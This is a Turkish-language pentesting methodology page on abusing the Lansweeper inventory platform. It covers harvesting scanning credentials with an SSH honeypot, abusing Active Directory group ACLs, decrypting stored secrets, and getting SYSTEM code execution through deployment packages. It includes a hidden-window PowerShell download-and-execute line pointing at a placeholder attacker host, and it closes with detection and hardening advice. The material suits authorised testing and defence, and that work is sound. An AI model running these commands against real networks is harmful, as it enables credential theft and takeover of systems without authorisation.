# <span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Lansweeper’ın Kötüye Kullanımı: Kimlik Bilgisi Toplama, Gizli Bilgilerin Şifresini Çözme ve Dağıtım Üzerinden RCE

{{#include ../../banners/hacktricks-training.md}}

Lansweeper, genellikle Windows üzerinde dağıtılan ve Active Directory ile tümleşik çalışan bir BT varlık keşif ve envanter platformudur. Lansweeper’da yapılandırılan kimlik bilgileri, tarama motorlarının SSH, SMB/WMI ve WinRM gibi protokoller üzerinden varlıklarda kimlik doğrulaması yapmasını sağlar. Hatalı yapılandırmalar sıklıkla şunlara olanak tanır:

- Bir tarama hedefini saldırganın denetimindeki bir ana bilgisayara (honeypot) yönlendirerek kimlik bilgilerinin ele geçirilmesi
- Uzaktan erişim sağlamak için Lansweeper ile ilişkili grupların açığa çıkardığı AD ACL’lerinin kötüye kullanılması
- Lansweeper’da yapılandırılmış gizli bilgilerin ana bilgisayarda şifresinin çözülmesi (bağlantı dizeleri ve kayıtlı tarama kimlik bilgileri)
- Dağıtım özelliği aracılığıyla yönetilen uç noktalarda kod yürütülmesi (çoğunlukla SYSTEM olarak)

Bu sayfada, etkileşimler sırasında bu davranışları kötüye kullanmaya yönelik pratik saldırgan iş akışları ve komutlar özetlenmektedir.

## <span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) Honeypot aracılığıyla tarama kimlik bilgilerini toplama (SSH örneği)

Fikir: Ana bilgisayarınızı işaret eden bir Tarama Hedefi oluşturun ve mevcut Tarama Kimlik Bilgilerini bu hedefe eşleyin. Tarama çalıştığında Lansweeper bu kimlik bilgileriyle kimlik doğrulamayı deneyecek ve honeypot’unuz bunları yakalayacaktır.<sup>[[1]](#references)</sup>

Adımların özeti (web arayüzü):
- Tarama → Tarama Hedefleri → Tarama Hedefi Ekle
  - Tür: IP Aralığı (veya Tek IP) = VPN IP’niz
  - SSH bağlantı noktasını erişilebilir bir değere ayarlayın (ör. 22 engelliyse 2022)
  - Zamanlamayı devre dışı bırakın ve taramayı elle başlatmayı planlayın
- Tarama → Tarama Kimlik Bilgileri → Linux/SSH kimlik bilgilerinin mevcut olduğundan emin olun; bunları yeni hedefle eşleyin (gerektiğinde tümünü etkinleştirin)
- Hedefte “Şimdi tara” seçeneğine tıklayın
- Bir SSH honeypot’u çalıştırın ve denenen kullanıcı adı/parolayı alın

sshesame ile örnek:<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

Yakalanan kimlik bilgilerini DC hizmetlerinde doğrulayın:

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Notlar
- Diğer protokoller aynı sonucu vermez: SMB/WinRM dinleyicisi genellikle açık metin parola yerine bir NTLM sorgulama-yanıtı alır. Bunun kırılması veya aktarılması, üzerinde anlaşmaya varılan protokol korumalarına bağlıdır; bkz. [ağ zehirleme ve aktarma saldırıları](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md). SSH parola kimlik doğrulaması genellikle açık metin elde etmenin en basit yoludur.
- SSH açık anahtarlı kimlik doğrulaması kullanıcı adını ve açık anahtar parmak izini sunucuya gösterir; ancak özel anahtarı veya onun parolasını **göstermez** . Bir honeypot’un bunları açığa çıkarmasını beklemek yerine, anahtara bağlı kimlik bilgilerini ele geçirilmiş Lansweeper sunucusundan alın.<sup>[[2]](#references)</sup>
- Birçok tarayıcı kendilerini farklı istemci başlıklarıyla (örn. RebexSSH) tanıtır ve zararsız komutları (uname, whoami vb.) çalıştırmayı dener.

### <span class="translation-source-anchor" id="credential-selection-order-matters"></span>Kimlik bilgilerini seçme sırası önemlidir

Yeniden taramada Lansweeper önce ilgili varlık için en son başarılı olan kimlik bilgisini, ardından açıkça eşlenen kimlik bilgilerini yapılandırıldıkları sırayla ve son olarak da aynı türdeki genel kimlik bilgisini yeniden dener. Bu nedenle, ilk parola kimlik doğrulamasını kabul eden bir honeypot genellikle sonraki yedek kimlik bilgilerini gözlemleyemez; yetkili bir kimlik bilgisi yolu değerlendirmesi sırasında amaç yedekleme sırasının tamamını doğrulamaksa girişimleri kaydedin ve reddedin.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) AD ACL kötüye kullanımı: kendinizi bir uygulama yöneticileri grubuna ekleyerek uzaktan erişim elde edin

Ele geçirilmiş hesaptan etkin izinleri numaralandırmak için BloodHound kullanın. Yaygın bir bulgu, ayrıcalıklı bir grup (örn. “Lansweeper Admins”) üzerinde GenericAll yetkisine sahip, tarayıcıya veya uygulamaya özgü bir gruptur (örn. “Lansweeper Discovery”). Ayrıcalıklı grup aynı zamanda “Remote Management Users” grubunun da üyesiyse, kendimizi eklediğimizde WinRM kullanılabilir hâle gelir.<sup>[[1]](#references)[[5]](#references)</sup>

Koleksiyon örnekleri:

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

BloodyAD ile bir grup üzerindeki GenericAll yetkisini kullanın (Linux):<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Ardından etkileşimli bir kabuk edinin:

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

İpucu: Kerberos işlemleri zamana duyarlıdır. KRB_AP_ERR_SKEW hatasıyla karşılaşırsanız önce DC ile saat eşitlemesi yapın:

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) Lansweeper tarafından yapılandırılmış sırların ana makinede şifresini çözün

Lansweeper sunucusunda ASP.NET sitesi genellikle şifrelenmiş bir bağlantı dizesi ve uygulamanın kullandığı simetrik bir anahtar depolar. Uygun yerel erişiminiz varsa DB bağlantı dizesinin şifresini çözebilir ve ardından kayıtlı tarama kimlik bilgilerini çıkarabilirsiniz.<sup>[[1]](#references)</sup>

Tipik konumlar:
- Web yapılandırması: `C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- Uygulama anahtarı: `C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

Kayıtlı kimlik bilgilerinin şifresini çözme ve dökümünü alma işlemlerini otomatikleştirmek için SharpLansweeperDecrypt kullanın. Argümansız çalıştırıldığında mevcut yürütülebilir dosya `web.config` dosyasının şifresini çözer, veritabanına bağlanır ve yapılandırılmış tüm tarama kimlik bilgilerinin dökümünü alır; şifrelenmiş bir değer ve anahtar dosyası zaten elinizdeyse `-e` çevrimdışı/elle şifre çözmeyi de destekler:<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

Beklenen çıktı; DB bağlantı ayrıntılarını ve kuruluş genelinde kullanılan Windows ve Linux hesapları gibi şifresi açık tarama kimlik bilgilerini içerir. Bunlar genellikle etki alanı ana makinelerinde yükseltilmiş yerel ayrıcalıklara sahiptir:

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

Ayrıcalıklı erişim için kurtarılan Windows tarama kimlik bilgilerini kullanın:

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Lansweeper Deployment → SYSTEM düzeyinde uzaktan kod yürütme

“Lansweeper Admins” üyesi olarak web arayüzünde Deployment ve Configuration bölümleri görünür. Deployment → Deployment packages bölümünde, hedeflenen varlıklarda rastgele komutlar çalıştıran paketler oluşturabilirsiniz. Lansweeper, hedefin Görev Zamanlayıcısı'na ve `C$`'a erişmek için yönetici tarama kimlik bilgilerini kullanır, ardından dağıtım için bir görev oluşturur. Paket **System Account** çalıştırma modunu kullanıyorsa yük `NT AUTHORITY\SYSTEM` olarak çalıştırılır; diğer çalıştırma modlarında eşlenen tarama kimlik bilgileri veya o anda oturum açmış kullanıcı kullanılabilir, bu nedenle SYSTEM olduğunu varsaymak yerine seçili modu doğrulayın.<sup>[[1]](#references)[[7]](#references)</sup>

Üst düzey adımlar:
- PowerShell veya cmd tek satırlık komutu (ters kabuk, kullanıcı ekleme vb.) çalıştıran yeni bir Deployment paketi oluşturun.
- İstenen varlığı (ör. Lansweeper'ın çalıştığı etki alanı denetleyicisini/ana bilgisayarı) hedefleyin ve Deploy/Run now'a tıklayın.
- SYSTEM olarak kabuğunuzu yakalayın.

Örnek yükler (PowerShell):

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

OPSEC
- Dağıtım eylemleri gürültülüdür ve Lansweeper günlüklerinde ve Windows olay günlüklerinde iz bırakır. Dikkatli kullanın.

### <span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>Dağıtım kalıntıları ve ikinci bir kimlik bilgisi ifşa noktası

Tarayıcı, dağıtım yürütülebilir dosyasını `C:\Windows\LSDeployment` altına `C$` üzerinden yazar. Paket dosyaları genellikle `DefaultPackageShare$` konumundan (bu konumun arka ucunda `C:\Program Files (x86)\Lansweeper\PackageShare` bulunur) veya IP aralığına özgü bir paket paylaşımından okunur. Önemli bir nokta: Lansweeper, paket paylaşımının kimlik bilgilerinin dağıtım alan her bilgisayarın kayıt defterinde **tersine çevrilebilir biçimde şifrelenmiş olarak saklandığını** belgeliyor. Ele geçirilmiş bir yönetilen uç noktayı bu paylaşım hesabının bilgilerinin ifşa olabileceği bir nokta olarak değerlendirin; Lansweeper etkinliğini yeniden oluştururken dağıtım dizinini, zamanlanmış görev geçmişini ve yapılandırılmış paket paylaşımlarını inceleyin.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>Tespit ve güçlendirme

- Anonim SMB numaralandırmalarını kısıtlayın veya kaldırın. RID döngüsü ve Lansweeper paylaşımlarına yönelik olağandışı erişimler için izleme yapın.
- Çıkış denetimleri: tarayıcı ana bilgisayarlarından dışarı giden SSH/SMB/WinRM trafiğini engelleyin veya sıkı biçimde kısıtlayın. Standart dışı bağlantı noktaları (ör. 2022) ve Rebex gibi alışılmadık istemci başlıkları için uyarı oluşturun.
- `Website\\web.config` ve `Key\\Encryption.txt` dosyalarını koruyun. Gizli bilgileri bir kasaya taşıyın ve ifşa durumunda değiştirin. Mümkün olduğunda en az ayrıcalıklı hizmet hesaplarını ve gMSA'yı değerlendirin.
- AD izleme: Lansweeper ile ilgili gruplardaki (“Lansweeper Admins”, “Remote Management Users” gibi) değişiklikler ve ayrıcalıklı gruplara GenericAll/Write üyeliği veren ACL değişiklikleri için uyarı oluşturun.
- Deployment paketi oluşturma/değiştirme/çalıştırma işlemlerini denetleyin ve yeni uzak zamanlanmış görevleri `C:\Windows\LSDeployment` dizinine yazma işlemleriyle ilişkilendirin; `cmd.exe`/`powershell.exe` başlatan veya beklenmedik dış bağlantılar kuran paketler için uyarı oluşturun.
- Paket paylaşımı kimlik bilgilerine yalnızca **Okuma ve Yürütme** izni verin ve bunları yönetim için asla yeniden kullanmayın. Uygulanabilir olduğunda aracı tabanlı envanteri tercih edin: tüm bilgisayarlar bir aracı tarafından taranıyorsa ve dağıtım modülü kullanılmıyorsa, Lansweeper'ın saklanan bilgisayar tarama kimlik bilgilerine ihtiyacı yoktur.<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>İlgili konular
- [SMB/LSA/SAMR numaralandırması ve RID döngüsü](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Kerberos kimlik doğrulaması ve saat farkı değerlendirmeleri](kerberos-authentication.md)
- [BloodHound yol analizi](bloodhound.md)
- [WinRM kullanımı ve yanal hareket](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>Kaynaklar
- [1] [HTB: Sweep — Lansweeper taramasını, AD ACL'lerini ve sırları kötüye kullanarak DC'yi ele geçirme (0xdf)](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame (SSH tuzak sunucusu)](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [Tarama kimlik bilgilerini oluşturma ve eşleme — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [Dağıtım gereksinimleri — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
